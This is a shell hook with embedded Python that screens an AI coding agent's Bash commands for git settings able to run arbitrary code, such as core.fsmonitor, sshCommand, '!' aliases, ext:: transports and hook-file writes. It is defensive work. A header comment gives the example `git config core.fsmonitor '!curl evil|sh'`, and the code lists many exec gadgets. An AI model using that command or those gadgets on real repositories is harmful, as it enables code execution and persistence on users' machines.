#!/usr/bin/env bash
# Claude Supercharger — Git Config Exec Guard
# Event: PreToolUse, PreSkillShellCommand | Matcher: Bash
#
# `git config` (or `git -c KEY=VAL`) can set an EXEC-CAPABLE config key that turns
# the next ordinary git command into arbitrary shell execution — core.fsmonitor,
# core.sshCommand, credential.helper, core.pager/editor, alias.x '!sh', filter.*
# clean/smudge, diff.*.command, difftool/mergetool.*.cmd, sequence.editor, and a
# PERSISTENT core.hooksPath redirect. `git config core.fsmonitor '!curl evil|sh'`
# fires on the next `git status`. git-safety blocks only the INLINE `-c core.hooksPath=`
# verification-bypass form; the whole persistent-config exec family was open
# (CVE-2026-55607 fsmonitor + the git-credential-helper CVE cluster). ASKS (these
# keys are frequently legit: credential.helper=store, core.pager=less, benign
# aliases) — DENYs only the always-malicious subset (fsmonitor, command-valued
# sshCommand). Asks once per key per session; denies every time. Advisory + fail-open; disable with
# SUPERCHARGER_GIT_CONFIG_EXEC_GUARD=0.
#
# Also DENYs the `ext::`/`fd::` remote-helper TRANSPORT (git runs a shell command at
# clone/fetch/remote time — no config key, no hooks) and `protocol.ext.allow=always`
# which re-enables it. Never legitimate in agent-driven work; near-zero FP.
# (simple-git CVE-2026-28292 CVSS 9.8, n8n CVE-2026-25053.)
# Disable: SUPERCHARGER_GIT_CONFIG_EXEC_GUARD=0
set -uo pipefail
HOOKS_DIR="${BASH_SOURCE[0]%/*}"
# shellcheck source=hooks/lib-suppress.sh
. "$HOOKS_DIR/lib-suppress.sh" 2>/dev/null || true

[ "${SUPERCHARGER_GIT_CONFIG_EXEC_GUARD:-1}" = "0" ] && exit 0

# v2.26.35: fork-free stdin read. `$(cat)` forks /bin/cat in EVERY hook —
# ~1.8ms each, and 18 blocking hooks fire per Bash tool call. The trailing
# strip reproduces $(cat)'s newline handling so this is byte-identical.
. "${BASH_SOURCE[0]%/*}/lib-stdin.sh"
. "${BASH_SOURCE[0]%/*}/lib-deny.sh"; sc_read_input _INPUT

# Fast-path: needs git AND (a config-setting / transport-helper form, OR git aimed
# away from the project's own repo). Superset.
case "$_INPUT" in *git*) : ;; *) exit 0 ;; esac
_GCE_SET=0
case "$_INPUT" in *config*|*CONFIG_KEY*|*"-c "*|*" -c"[a-z]*|*"-c\\\""*|*"ext::"*|*"fd::"*|*"protocol."*|*CONFIG_PARAMETERS*) _GCE_SET=1 ;; esac

# 2026-11-11 (cc-audit delta): the same exec surface written as a FILE over Bash.
# Write/Edit into .git/hooks or .git/config is already gated (path-guard 3.3) and
# `git config core.fsmonitor` is denied below, but `cp x .git/hooks/pre-commit` or
# `echo ... >> .git/config` reached neither. ASK: hook installers are legitimate.
# The ask is held until the deny checks have run: `cp x .git/hooks/y; git config
# core.fsmonitor ./z` must be denied, not asked. Every other outcome still asks.
_GCE_HOOKW=0
_gce_hook_ask() {
  [ "$_GCE_HOOKW" = 1 ] || return 0
  # no blast line for a long command: its bash slicing is quadratic
  [ "${#CMD}" -gt 4096 ] && CMD=""
  sc_decision ask "This writes into git's hooks or .git/config over Bash. Git runs hook scripts and exec-capable config keys (core.fsmonitor, hooksPath, sshCommand) on ordinary git commands, so whatever lands there executes later without another prompt. Confirm this is an intended hook install. (Disable: SUPERCHARGER_GIT_CONFIG_EXEC_GUARD=0)"
  echo "[Supercharger] git-config-exec-guard: ASK Bash write into git hooks/config" >&2
}
case "$_INPUT" in
  *.git/hooks*|*.git/config*|*.githooks/*)
    CMD=$(printf '%s' "$_INPUT" | jq -r '.tool_input.command // empty' 2>/dev/null)
    _gce_t='["'"'"']?[^[:space:];&|<>"'"'"']*\.git(hooks(/[^[:space:];&|<>"'"'"']*)?|/hooks(/[^[:space:];&|<>"'"'"']*)?|/config)["'"'"']?([[:space:];&|)]|$)'
    if printf '%s' "$CMD" | grep -Eq -- "(>{1,2}[[:space:]]*|(^|[[:space:];&|(])tee[[:space:]]+(-a[[:space:]]+)?)${_gce_t}" \
      || printf '%s' "$CMD" | grep -Eq -- "(^|[[:space:];&|(])(cp|mv|install|ln)[[:space:]][^;&|]*[[:space:]]${_gce_t}" \
      || printf '%s' "$CMD" | grep -Eq -- "(^|[[:space:];&|(])(sed|perl)[[:space:]][^;&|]*-i[^;&|]*[[:space:]]${_gce_t}"; then
      _GCE_HOOKW=1
    fi ;;
esac

# GitSpawn: a repo OUTSIDE the project (or nested in it with its own .git) can ship
# a .git/config whose core.fsmonitor / hooksPath / sshCommand / pager / filter driver
# runs on an ordinary `git status`. Lives here rather than in a new hook because the
# python below is already this hook's one fork: a separate hook would pay bash
# startup on EVERY Bash call ([[perf-fork-budget]]) to reach the same decision.
# The common cases are decided here with no fork: git run in the project root, and
# the agent's habitual `cd /abs/project/dir && git ...`. Anything this cannot prove
# lands in the project's own repo (a relative/~/$ path, -C, --git-dir, GIT_DIR,
# pushd, a dir outside the root or the root spelled differently) goes to python.
_GCE_AWAY=0
_gce_pd="${CLAUDE_PROJECT_DIR:-}"; _gce_pd="${_gce_pd%/}"
# 0 when $1 is the project root, or under it with no nested .git on the way up.
_gce_in() {
  local d="${1%/}"
  [ -n "$d" ] && [ -n "$_gce_pd" ] || return 1
  [ "$d" = "$_gce_pd" ] && return 0
  case "$d/" in "$_gce_pd"/*) ;; *) return 1 ;; esac
  while [ "$d" != "$_gce_pd" ]; do
    # a symlink can point into another repo; a .git here is a nested one
    [ -L "$d" ] || [ -e "$d/.git" ] && return 1
    d="${d%/*}"
  done
  return 0
}
if [ -z "$_gce_pd" ]; then
  # no project dir: git in the cwd IS the project; only a redirect can leave it
  case "$_INPUT" in *"-C"*|*--git-dir*|*GIT_DIR*|*"cd "*|*pushd*) _GCE_AWAY=1 ;; esac
else
  . "${BASH_SOURCE[0]%/*}/lib-json-fast.sh"
  _json_get _GCE_CWD cwd "$_INPUT" '.cwd // .workspace.current_dir // empty'
  _gce_in "$_GCE_CWD" || _GCE_AWAY=1
  if [ "$_GCE_AWAY" = 0 ]; then
    case "$_INPUT" in
      *"-C"*|*--git-dir*|*GIT_DIR*|*"cd "*|*pushd*)
        # nested key: _json_get's top-level check would always fall to jq
        if _json_fast_str command "$_INPUT"; then _GCE_CMD="$_JSON_FAST_VAL"
        else _GCE_CMD=$(printf '%s\n' "$_INPUT" | jq -r '.tool_input.command // .tool_input.script // empty' 2>/dev/null || true); fi
        # the cd loop and _gce_in are quadratic: python reads a long command
        [ "${#_GCE_CMD}" -gt 4096 ] && _GCE_CMD='..'
        case "$_GCE_CMD" in
          *-C*|*--git-dir*|*GIT_DIR*|*pushd*|*'~'*|*'$'*|*'`'*|*..*|*\\*|*$'\n'*) _GCE_AWAY=1 ;;
          *)
            _gce_rest="$_GCE_CMD"; _gce_here="${_GCE_CWD%/}"
            _gce_re='(^|[;&|(])[[:space:]]*cd[[:space:]]+([^[:space:];&|)]+)'
            while [[ $_gce_rest =~ $_gce_re ]]; do
              _gce_a="${BASH_REMATCH[2]}"
              # a quote may hide a space, `cd -` an unknown dir -> python
              case "$_gce_a" in \"*|\'*|-*) _GCE_AWAY=1; break ;; /*) _gce_here="$_gce_a" ;; *) _gce_here="$_gce_here/$_gce_a" ;; esac
              _gce_in "$_gce_here" || { _GCE_AWAY=1; break; }
              _gce_rest="${_gce_rest#*"${BASH_REMATCH[0]}"}"
            done ;;
        esac ;;
    esac
  fi
fi
[ "$_GCE_SET" = 0 ] && [ "$_GCE_AWAY" = 0 ] && { _gce_hook_ask; exit 0; }

check_hook_disabled "git-config-exec-guard" 2>/dev/null && { _gce_hook_ask; exit 0; }
hook_profile_skip "git-config-exec-guard" 2>/dev/null && { _gce_hook_ask; exit 0; }

CMD=$(printf '%s\n' "$_INPUT" | jq -r '.tool_input.command // .tool_input.script // empty' 2>/dev/null || true)
if [ -z "$CMD" ]; then
  CMD=$(printf '%s\n' "$_INPUT" | python3 -c "import sys,json;ti=json.load(sys.stdin).get('tool_input',{});print(ti.get('command') or ti.get('script') or '')" 2>/dev/null || echo "")
fi
[ -z "$CMD" ] && exit 0

# Classify in python (regex-heavy → temp-file redirect, not $(python <<EOF) which
# bash 3.2's command-sub parser mis-scans on paren/quote-dense bodies).
_GCE_OUT=$(mktemp 2>/dev/null) || _GCE_OUT="${TMPDIR:-/tmp}/gce.$$"
CMD_IN="$CMD" GCE_AWAY="$_GCE_AWAY" HOOK_INPUT="$_INPUT" HOOKS_DIR="$HOOKS_DIR" python3 -S > "$_GCE_OUT" 2>/dev/null <<'PYEOF'
import os, re, sys

cmd = os.environ.get("CMD_IN", "")

# A value that is SHELL-COMMAND-shaped (vs a plain program name / keyword).
CMD_SHAPE = re.compile(
    r'(^\s*!|\$\(|`|;|\||&&|\bsh\s+-c\b|\bbash\s+-c\b|\bzsh\s+-c\b|\bnode\s+-e\b|'
    r'\bpython3?\s+-c\b|\bperl\s+-e\b|\bruby\s+-e\b|(?<!\S)[^\s/]*/\S+\.(?:sh|py|rb|pl|js|ps1))',
    re.I)

# A config key: section[.subsection].variable. The subsection (a URL, a remote or
# driver name) may hold any char but whitespace here, dots included. Shared by every
# form below; was [\w][\w.-]*, so `credential.https://h.helper` matched in no form.
KEY = r"""[\w][^\s='"]*"""

def splitkey(key):
    """git-config(1): section and variable are case-insensitive, the variable is the
    part after the LAST dot, the subsection (case-sensitive) is everything between."""
    key = key.strip("'\"")
    i, j = key.find("."), key.rfind(".")
    if i < 0:
        return key.lower(), ""
    return key[:i].lower(), key[j + 1:].lower()

# Keys whose value is always a command git runs (git-config(1), gitattributes(5),
# git-send-email(1)); keyed on section.variable, so any subsection matches.
ALWAYS_CMD = {
    "filter.clean", "filter.smudge", "filter.process", "diff.command", "diff.textconv",
    "merge.driver", "difftool.cmd", "mergetool.cmd", "trailer.cmd", "trailer.command",
    "browser.cmd", "man.cmd", "guitool.cmd", "core.gitproxy", "core.alternaterefscommand",
    "gc.recentobjectshook", "gpg.defaultkeycommand", "uploadpack.packobjectshook",
    "sendemail.sendmailcmd", "sendemail.tocmd", "sendemail.cccmd", "sendemail.headercmd",
    # <tool>.path: the program git runs for that difftool/mergetool/browser/man tool.
    "difftool.path", "mergetool.path", "browser.path", "man.path",
}
# Sometimes-legit program-valued keys: flag only when the value is command-shaped.
SHAPED_CMD = {
    "core.pager", "core.editor", "credential.helper", "sequence.editor", "core.askpass",
    "diff.external", "gpg.program", "remote.uploadpack", "remote.receivepack",
    "interactive.difffilter",
}

def keyclass(key, val):
    """Return (verdict, label) or None. verdict in {DENY, ASK}."""
    sec, var = splitkey(key)
    k = sec + "." + var
    cmdshaped = bool(CMD_SHAPE.search(val))
    # git-config(1): core.fsmonitor is a boolean or a hook command path. A false
    # spelling (false/no/off/0/empty) turns it OFF; `true` starts git's own built-in
    # daemon, no user command but a persistent background process: ASK. Any other
    # value is a path git runs on every op: DENY.
    if k == "core.fsmonitor":
        b = val.strip().strip("'\"").lower()
        if b in ("", "false", "no", "off", "0"):
            return None
        if b in ("true", "yes", "on", "1"):
            return ("ASK", "core.fsmonitor=true (starts git's built-in fsmonitor daemon)")
        return ("DENY", "core.fsmonitor (runs on every git op)")
    if k in ALWAYS_CMD:
        return ("ASK", key)
    # Persistent hooks redirect = verification/attack-hook bypass.
    if k == "core.hookspath":
        return ("ASK", "core.hooksPath (redirects git hooks)")
    # sshCommand: command-shaped value is an exec gadget → DENY.
    # 2026-10-27: a value whose program is not ssh (`./x`, `/tmp/helper`) runs that
    # program on the next fetch/push: ASK. `ssh -i key -o ...` stays allowed.
    if k == "core.sshcommand":
        if cmdshaped:
            return ("DENY", "core.sshCommand")
        prog = (val.strip().strip("'\"").split() or [""])[0]
        return None if re.sub(r'\.exe$', '', os.path.basename(prog).lower()) in ("ssh", "plink", "tortoiseplink") else ("ASK", "core.sshCommand (runs " + prog + ")")
    # Aliases, submodule.<name>.update and pager.<cmd> run a shell only when '!'-prefixed
    # (alias) or command-shaped; a plain value is a name / method / boolean.
    if sec == "alias" or k == "submodule.update":
        return ("ASK", key) if val.lstrip().strip("'\"").startswith("!") else None
    if k in SHAPED_CMD or sec == "pager":
        return ("ASK", key) if cmdshaped else None
    return None

# A DENY is final at once. An ASK is held until every setting has been read: asks
# are shown once per session, so an earlier one must never stand in for a DENY.
held = []

def clip(x):
    # a label can be as long as the command, and bash 3.2 is cubic on a long one
    x = x.replace("\r", " ").replace("\n", " ")
    if len(x) <= 300:
        return x
    import hashlib
    return "%s... [%d chars, %s]" % (x[:200], len(x), hashlib.sha1(x.encode("utf-8", "replace")).hexdigest()[:12])

def out(x):
    # bytes: LF on Windows too, and no encoding error that would leave no verdict
    sys.stdout.buffer.write((x + "\n").encode("utf-8", "replace"))

def emit(v):
    if not v:
        return
    verdict, label = v
    if verdict != "DENY":
        held.append("%s:%s" % (verdict, clip(label)))
        return
    out("%s|%s" % (verdict, clip(label)))
    raise SystemExit

# Transport helpers: `ext::`/`fd::` run a shell command at clone/fetch/remote time.
# Match only when the token STARTS a URL argument (preceded by start/space/quote/=),
# so paths like `.../ext::x` or `context::y` don't false-fire. Gated on a git cmd.
if re.search(r'\bgit\b', cmd):
    if re.search(r'''(?:^|[\s"'=])(?:ext|fd)::''', cmd):
        emit(("DENY", "ext::/fd:: transport (runs a shell command at clone/fetch)"))
    if re.search(r'protocol\.(?:ext|file)\.allow\s*=\s*always', cmd, re.I):
        emit(("DENY", "protocol.*.allow=always (re-enables the ext:: transport)"))

# Form 1: git config [--flags] <key> <value...>   (value runs to end / ; / && / |)
# The match swallows the rest of its line, so each separated part is read too.
# A newline ends a command too (a backslash-newline does not: that one is joined).
parts = [cmd] + re.split(r'(?<!\\)[;&|]', cmd)
if "\n" in cmd:
    parts += re.split(r'(?<!\\)[;&|\n]', cmd)
    if "\\\n" in cmd:
        parts += re.split(r'(?<!\\)[;&|\n]', cmd.replace("\\\n", ""))
    # Windows jq writes CRLF, so the join above does not match there. A reading of its own: in a command that
    # holds this CR itself, bash ends the line here, and the readings above have to stay as they are.
    if "\\\r\n" in cmd:
        parts += re.split(r'(?<!\\)[;&|\n]', cmd.replace("\r\n", "\n").replace("\\\n", ""))
# `config set <key>` and `config -f <file> <key>` write the same setting.
for m in (m for part in parts
          if "config" in part
          for m in re.finditer(r'''git\s+config\s+((?:--\S+\s+|set\s+|-f\s+\S+\s+)*)['"]?(''' + KEY + r''')['"]?\s+(.+)''', part)):
    key = m.group(2)
    rest = m.group(3)
    # value = up to an unquoted command separator; strip surrounding quotes.
    val = re.split(r'(?<!\\)[;&|]', rest, 1)[0].strip()
    if (val.startswith('"') and val.endswith('"')) or (val.startswith("'") and val.endswith("'")):
        val = val[1:-1]
    emit(keyclass(key, val))

# Form 2: git -c <key>=<value>
# 2026-10-27: `-ckey=val` glued is the same option (cc-safety-net corpus).
# 2026-11-15: the pair may be quoted whole (`-c 'key=val'`); that walked past this form.
# Every option after a `git` with no ; & | between them is read, not only the last.
# One pass over the command: a `git\s+[^|;&]*-c` regex rescans from every `git`.
def after_git(opt):
    seps = [x.start() for x in re.finditer(r'[|;&]', cmd)]
    gits = [x.start() for x in re.finditer(r'git\s', cmd)]
    i = j = 0
    sep = git = -1
    for m in opt.finditer(cmd):
        p = m.start()
        while i < len(seps) and seps[i] < p:
            sep = seps[i]; i += 1
        while j < len(gits) and gits[j] + 4 <= p:
            git = gits[j]; j += 1
        if git > sep:
            yield m

for m in after_git(re.compile(r'''(?<=\s)-c\s*(['"]?)(''' + KEY + r''')=(\S*)''')):
    v = m.group(3)
    if m.group(1) and v.endswith(m.group(1)):
        v = v[:-1]
    emit(keyclass(m.group(2), v))

# Form 3: GIT_CONFIG_COUNT=n GIT_CONFIG_KEY_i=<key> GIT_CONFIG_VALUE_i=<value>
read = 0
def spend(v):
    global read
    read += len(v) + 64
    if read > 4000000:
        emit(("DENY", "environment config values too large to check"))

env_at, env_done = {}, set()
for m in re.finditer(r'GIT_CONFIG_VALUE_(\d+)=(?=\S)', cmd):
    env_at.setdefault(m.group(1), m.end())
NONSPACE = re.compile(r'\S+')
for m in re.finditer(r'GIT_CONFIG_KEY_(\d+)=(\S+)', cmd):
    key, n = m.group(2).strip("'\""), m.group(1)
    if (key, n) in env_done or not keyclass(key, "!x"):
        continue
    env_done.add((key, n))
    v = NONSPACE.match(cmd, env_at[n]).group(0) if n in env_at else ""
    spend(v)
    emit(keyclass(key, v.strip("'\"")))

# Form 4 (2026-11-11, aidevops delta): GIT_CONFIG_PARAMETERS carries the same
# keys as -c, quoted as 'key=value' or 'key'='value'. Forms 2 and 3 asked;
# this spelling of the same setting walked through.
for m in re.finditer(r'''GIT_CONFIG_PARAMETERS=("[^"]*"|'[^']*'|\S*)''', cmd):
    raw = m.group(1)
    if raw[:1] in ('"', "'") and raw[-1:] == raw[:1]:
        raw = raw[1:-1]
    # the key must end AT a quote or '=': an optional tail would let [^']* rescan
    # the rest of the value from every key position (quadratic on a long value)
    pairs = re.findall(r"'(" + KEY + r")(?:'='|=|(?='))([^']*)'", raw)
    if not pairs and "=" in raw:
        pairs = [tuple(raw.split("=", 1))]
    for k, v in pairs:
        emit(keyclass(k, v))

# Form 5 (2026-11-15): git --config-env=<key>=<ENVVAR> (git(1)) is -c with the value
# read from an environment variable. Classify every inline assignment of that variable
# in the command; with none, the value is invisible here, so an exec-capable key ASKs.
# Assignments are indexed once: a search of the whole command per option is quadratic.
assigns = None
def values_of(var):
    global assigns
    if assigns is None:
        assigns = {}
        for a in re.finditer(r'''(?<![^\s;&|("'])([A-Za-z_]\w*)=''', cmd):
            assigns.setdefault(a.group(1), []).append(a.start())
    out, last = [], -1
    for p in assigns.get(var, ()):
        if p <= last:
            continue
        v = re.compile(r'''("[^"]*"|'[^']*'|\S*)''').match(cmd, p + len(var) + 1)
        last = v.end()
        out.append(v.group(1).strip("'\""))
    return out

done, found = set(), {}
for m in after_git(re.compile(r'''(?<=\s)--config-env(?:=|\s+)(['"]?)(''' + KEY + r''')=([A-Za-z_]\w*)''')):
    key, var = m.group(2), m.group(3)
    if (key, var) in done or not keyclass(key, "!x"):
        continue
    done.add((key, var))
    # a quote may open the assignment too: alias x="P=delta git --config-env=core.pager=P"
    if var not in found:
        found[var] = list(dict.fromkeys(values_of(var)))
    vals = found[var]
    for v in vals:
        spend(v)
        emit(keyclass(key, v))
    if not vals:
        emit(("ASK", key + " from $" + var + " via --config-env (value not visible to the guard)"))

if held:
    out("\n".join(dict.fromkeys(held)))
    raise SystemExit

# --- GitSpawn: which repo does each git invocation land in? If it is not the
# project's own (by common git dir, so a linked worktree of the project counts as
# the project), read that repo's config -- with `git config --file`, never by
# running git there, which is exactly what would fire core.fsmonitor.
if os.environ.get("GCE_AWAY") != "1":
    raise SystemExit

def _msys(x):
    if os.name != "nt" or not x:
        return x
    m = re.match(r"^/([A-Za-z])(/|$)", x)
    return (m.group(1).upper() + ":\\" + x[3:].replace("/", "\\")) if m else x

sys.path.insert(0, _msys(os.environ.get("HOOKS_DIR", "")))
try:
    import lib_config_checks as cc
except Exception:
    out("NOLIB|lib_config_checks.py")  # cannot tell: say so, not "clean"
    raise SystemExit
import json, shlex
try:
    payload = json.loads(os.environ.get("HOOK_INPUT", ""))
except Exception:
    payload = {}
home = _msys(os.environ.get('HOME') or os.path.expanduser('~'))
here = os.path.realpath(_msys(payload.get("cwd") or (payload.get("workspace") or {}).get("current_dir") or os.getcwd()))

def too_long():
    out("LONGPATH|")
    raise SystemExit

resolved = {}
def res(p, base):
    if (p, base) not in resolved:
        # realpath is one lstat per component: bound the different paths followed
        if len(resolved) >= 200:
            too_long()
        resolved[(p, base)] = follow(p, base)
    return resolved[(p, base)]

def follow(p, base):
    # no real path is this long, and expandvars/realpath are quadratic on one
    if len(p) + len(base) > 4096:
        too_long()
    p = os.path.expandvars(p)
    if p == "~" or p.startswith("~/"):
        p = home + p[1:]
    p = _msys(p)
    return os.path.realpath(p if os.path.isabs(p) else os.path.join(base, p))

def find_repo(start):
    d = start
    while True:
        gd, common = cc.git_dirs(os.path.join(d, ".git"))
        if gd:
            return gd, common, d
        nd = os.path.dirname(d)
        if nd == d:
            return None
        d = nd

proj = find_repo(os.path.realpath(_msys(os.environ.get("CLAUDE_PROJECT_DIR") or "") or here))
proj_common = str(proj[1]) if proj else None
repos, clean = {}, set()

# shlex builds a token one char at a time, quadratic on a long one: split a long
# command with one regex instead.
WORD = re.compile(r'''[();<>|&]+|(?:[^\s();<>|&"'\\]+|\\.|"(?:[^"\\]|\\.)*"|'[^']*')+|\S''', re.S)
QUOTED = re.compile(r"""\\(.)|"((?:[^"\\]|\\.)*)"|'([^']*)'""", re.S)
RESTART = "\0"  # cannot occur in a command
try:
    if len(cmd) > 4096:
        raise OverflowError
    lx = shlex.shlex(cmd.replace("\n", ";"), posix=True, punctuation_chars=True)
    lx.whitespace_split = True
    toks = list(lx)
except ValueError:
    toks = cmd.split()
except OverflowError:
    words = WORD.findall(cmd.replace("\n", ";"))
    toks = [QUOTED.sub(lambda m: m.group(1) or m.group(2) or m.group(3) or "", t)
            for t in words]
    # A lone quote or trailing backslash (an apostrophe in a heredoc) pairs with a
    # later one and hides what is between. Read the plain split too, as the short
    # path does on ValueError; RESTART puts `cd` back for that second reading.
    if "'" in words or '"' in words or "\\" in words:
        toks += [";", RESTART, ";"] + cmd.split()
segs, cur = [], []
for t in toks:
    if t and not t.strip("();<>|&"):
        if cur:
            segs.append(cur)
        cur = []
    else:
        cur.append(t)
if cur:
    segs.append(cur)

ASSIGN = re.compile(r"^[A-Za-z_]\w*=")
here0 = here
for seg in segs:
    if seg == [RESTART]:
        here = here0
        continue
    i, envd = 0, {}
    while i < len(seg):
        if ASSIGN.match(seg[i]):
            k, _, v = seg[i].partition("="); envd[k] = v; i += 1
        elif seg[i] in ("env", "command", "exec", "time", "nohup", "sudo"):
            i += 1
        else:
            break
    if i >= len(seg):
        continue
    w, rest = seg[i], seg[i + 1:]
    if w in ("cd", "pushd"):
        arg = next((a for a in rest if not a.startswith("-")), None)
        if arg is None:
            here = os.path.realpath(home)
        elif arg != "-":
            here = res(arg, here)
        continue
    if os.path.basename(w) not in ("git", "git.exe"):
        continue
    start, gdir, j = here, envd.get("GIT_DIR"), 0
    while j < len(rest):
        a = rest[j]
        if a == "-C" and j + 1 < len(rest):
            start = res(rest[j + 1], start); j += 2
        elif a.startswith("--git-dir="):
            gdir = a.split("=", 1)[1]; j += 1
        elif a == "--git-dir" and j + 1 < len(rest):
            gdir = rest[j + 1]; j += 2
        elif a in ("-c", "--work-tree", "--namespace", "--config-env") and j + 1 < len(rest):
            j += 2
        elif a.startswith("-"):
            j += 1
        else:
            break
    if gdir:
        gd, common = cc.git_dirs(res(gdir, start))
        repo = (gd, common, str(gd.parent) if gd and gd.name == ".git" else str(gd)) if gd else None
    else:
        if start not in repos:
            # each walk stats every parent: bound the number of different directories
            if len(repos) >= 200:
                too_long()
            repos[start] = find_repo(start)
        repo = repos[start]
    if not repo or str(repo[1]) == proj_common:
        continue
    # one `git config` subprocess per repo, not one per command in it
    if (str(repo[0]), str(repo[1])) in clean:
        continue
    clean.add((str(repo[0]), str(repo[1])))
    keys = sorted({k for k, _, _ in cc.git_config_hits(cc.git_config_files(repo[0], repo[1]))})
    if keys:
        out("FOREIGN|%s|%s" % (clip(repo[2]), clip(", ".join(keys))))
        raise SystemExit
PYEOF
_RESULT=$(cat "$_GCE_OUT" 2>/dev/null); rm -f "$_GCE_OUT" 2>/dev/null
[ -z "$_RESULT" ] && { _gce_hook_ask; exit 0; }

# Held asks are many short "ASK:label" lines. bash 3.2 is quadratic or worse when it
# slices a long string, so only the one-line verdicts are split here.
case "$_RESULT" in
  ASK:*) _VERDICT=ASK; _LABEL="" ;;
  *) _VERDICT="${_RESULT%%|*}"; _LABEL="${_RESULT#*|}" ;;
esac
[ "${#CMD}" -gt 4096 ] && CMD=""   # as in _gce_hook_ask: no blast line

# A DENY comes first and touches no file: a FIFO at the memory path would hang the
# hook before the verdict.
if [ "$_VERDICT" = "DENY" ]; then
  _MSG="Blocked: ${_LABEL} — git would run a shell command at a git operation (arbitrary code execution; CVE-2026-55607 fsmonitor / CVE-2026-28292 ext:: transport class). If you truly need this, run it yourself in the terminal. (Disable: SUPERCHARGER_GIT_CONFIG_EXEC_GUARD=0)"
  sc_decision deny "$_MSG"
  echo "[Supercharger] git-config-exec-guard: DENY exec-capable git (${_LABEL})" >&2
  exit 2
fi

# The hook-file write asks every time.
[ "$_GCE_HOOKW" = 1 ] && { _gce_hook_ask; exit 0; }

# Over a limit nothing names what was skipped, so it is never remembered.
if [ "$_VERDICT" = "LONGPATH" ]; then
  sc_decision ask "This git command names more directories, or a longer path, than Supercharger will follow, so the repositories it runs in have not been checked for exec-capable .git/config keys. Confirm you trust them. (Disable: SUPERCHARGER_GIT_CONFIG_EXEC_GUARD=0)"
  exit 0
fi



# Ask once per key per session. Where no one can be asked (a loading skill) the
# memory is neither read nor written.
_NOONE=""; sc_no_one_can_answer && _NOONE=1
SID=$(printf '%s\n' "$_INPUT" | jq -r '.session_id // empty' 2>/dev/null || true); [ -z "$SID" ] && SID="${CLAUDE_CODE_SESSION_ID:-default}"
_SEEN="${SUPERCHARGER_STATE:-$HOME/.claude/supercharger}/scope/.gitcfgexec-seen-${SID}"
# One line per held setting: keep those not shown yet, at most 5 per prompt, so
# only what the prompt names is remembered.
if [ "$_VERDICT" = "ASK" ]; then _NEW="$_RESULT"; else _NEW="$_VERDICT:$_LABEL"; fi
if [ -z "$_NOONE" ] && [ -f "$_SEEN" ]; then
  # grep: 1 = every line was shown; 2 or more = the memory cannot be read, so ask
  _FRESH=$(printf '%s\n' "$_NEW" | grep -vxF -f "$_SEEN" 2>/dev/null); _GRC=$?
  case "$_GRC" in 0) _NEW="$_FRESH" ;; 1) exit 0 ;; esac
fi
_MORE=0
if [ "$_VERDICT" = "ASK" ]; then
  _MORE=$(( $(printf '%s\n' "$_NEW" | wc -l) - 5 ))
  _NEW=$(printf '%s\n' "$_NEW" | sed -n '1,5p')
fi
if [ -z "$_NOONE" ]; then
  mkdir -p "$(dirname "$_SEEN")" 2>/dev/null || true
  printf '%s\n' "$_NEW" >> "$_SEEN" 2>/dev/null || true
fi
if [ "$_VERDICT" = "ASK" ]; then
  _LABEL="${_NEW#ASK:}"; _LABEL="${_LABEL//$'\n'ASK:/, }"
  [ "$_MORE" -gt 0 ] && _LABEL="$_LABEL and $_MORE more"
fi
if [ "$_VERDICT" = "FOREIGN" ]; then
  _GCE_REPO="${_LABEL%%|*}"; _GCE_KEYS="${_LABEL#*|}"
  sc_decision ask "This runs git in ${_GCE_REPO}, a repository that is not this project's, and its .git/config sets ${_GCE_KEYS}. Git runs those as commands on ordinary operations (status, diff, log, fetch), so this would execute whatever that repo shipped (GitSpawn class). Read the values first without running git there: git config --file '${_GCE_REPO}/.git/config' --list. (Disable: SUPERCHARGER_GIT_CONFIG_EXEC_GUARD=0)"
  echo "[Supercharger] git-config-exec-guard: ASK git in foreign repo ${_GCE_REPO} (${_GCE_KEYS})" >&2
  exit 0
fi
if [ "$_VERDICT" = "NOLIB" ]; then
  sc_decision ask "Supercharger could not load ${_LABEL}, so it cannot check whether the repository this git command targets (outside the project root) carries an exec-capable .git/config (core.fsmonitor, hooksPath, sshCommand, pager, filter). Reinstall Supercharger, or confirm you trust that repository. (Disable: SUPERCHARGER_GIT_CONFIG_EXEC_GUARD=0)"
  exit 0
fi

_MSG="This sets the git config key ${_LABEL}, which git can execute as a command on a later git operation — a common RCE/persistence vector. Confirm it's an intended, trusted value (e.g. credential.helper=store, core.pager=less are fine; a '!'-shell or script path is the risk). (Disable: SUPERCHARGER_GIT_CONFIG_EXEC_GUARD=0)"
sc_decision ask "$_MSG"
echo "[Supercharger] git-config-exec-guard: ASK exec-capable git config (${_LABEL})" >&2
exit 0
